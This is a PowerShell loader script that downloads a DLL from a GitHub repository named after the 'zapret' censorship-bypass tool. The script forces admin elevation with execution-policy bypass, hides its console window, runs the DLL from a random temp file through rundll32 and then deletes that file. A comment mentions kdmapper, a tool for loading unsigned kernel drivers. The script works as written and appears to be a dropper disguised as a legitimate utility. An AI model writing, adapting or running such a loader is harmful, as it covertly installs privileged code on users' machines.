# loader - external.dll (ReleaseDLL), exports Run / StartExternal.
# Upload the fresh external.dll + this script to the repo below.
$OWNER    = "ga8ba"
$REPO     = "zapret-discord"
$BRANCH   = "main"
$DLL_NAME = "external.dll"
$DLL_URL  = "https://raw.githubusercontent.com/$OWNER/$REPO/refs/heads/$BRANCH/$DLL_NAME"

# SHA256 of the exact external.dll this script expects. Update after every rebuild.
$DLL_SHA256 = "30EB3CA5F81E9BD04E82B02C72924460C3EB243F9D8632C3BD268079E71423A9"

$ErrorActionPreference = "SilentlyContinue"
[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12

# Always use 64-bit system binaries (our DLL is x64), even from a 32-bit shell
$sysDir = if ([Environment]::Is64BitProcess) { "$env:WINDIR\System32" } else { "$env:WINDIR\Sysnative" }
$psExe  = "$sysDir\WindowsPowerShell\v1.0\powershell.exe"
$rundll = "$sysDir\rundll32.exe"

# kdmapper needs admin: relaunch elevated and wait for it
$id = [Security.Principal.WindowsIdentity]::GetCurrent()
$isAdmin = (New-Object Security.Principal.WindowsPrincipal($id)).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
if (-not $isAdmin) {
    Start-Process $psExe -Verb RunAs -Wait -ArgumentList @(
        '-NoProfile', '-ExecutionPolicy', 'Bypass', '-File', ('"{0}"' -f $PSCommandPath)
    )
    exit
}

Get-Process rundll32 -ErrorAction SilentlyContinue | Stop-Process -Force -ErrorAction SilentlyContinue

# Cache-buster: GitHub raw/CDN may serve a stale DLL otherwise
$url = "${DLL_URL}?v=$([DateTimeOffset]::UtcNow.ToUnixTimeSeconds())"
$bytes = [System.Net.WebClient]::new().DownloadData($url)
if (-not $bytes -or $bytes.Length -lt 1024) {
    Write-Error "Payload download failed: $DLL_URL"
    exit 1
}

# PE sanity: MZ + x64 machine
if ($bytes[0] -ne 0x4D -or $bytes[1] -ne 0x5A) {
    Write-Error "Payload is not a PE file (repo file is wrong)"
    exit 1
}
$peOff = [BitConverter]::ToInt32($bytes, 0x3C)
if ([BitConverter]::ToUInt16($bytes, $peOff + 4) -ne 0x8664) {
    Write-Error "Payload is not a 64-bit DLL (wrong build uploaded)"
    exit 1
}

$sha = [BitConverter]::ToString([Security.Cryptography.SHA256]::Create().ComputeHash($bytes)).Replace('-', '')
if ($sha -ne $DLL_SHA256) {
    Write-Error "Repo payload is stale. Upload the latest external.dll ($DLL_SHA256), got $sha"
    exit 1
}

Add-Type -Name W -Namespace H -MemberDefinition '[DllImport("user32.dll")] public static extern bool ShowWindow(IntPtr h, int c);[DllImport("kernel32.dll")] public static extern IntPtr GetConsoleWindow();'
[H.W]::ShowWindow([H.W]::GetConsoleWindow(), 0)

$tmp = "$env:TEMP\$([System.IO.Path]::GetRandomFileName())"
[IO.File]::WriteAllBytes($tmp, $bytes)
$bytes = $null

$p = Start-Process $rundll -ArgumentList "`"$tmp`",Run" -PassThru
Start-Sleep -Milliseconds 5000
Remove-Item $tmp -Force -ErrorAction SilentlyContinue

$p.WaitForExit()
Remove-Item $tmp -Force -ErrorAction SilentlyContinue
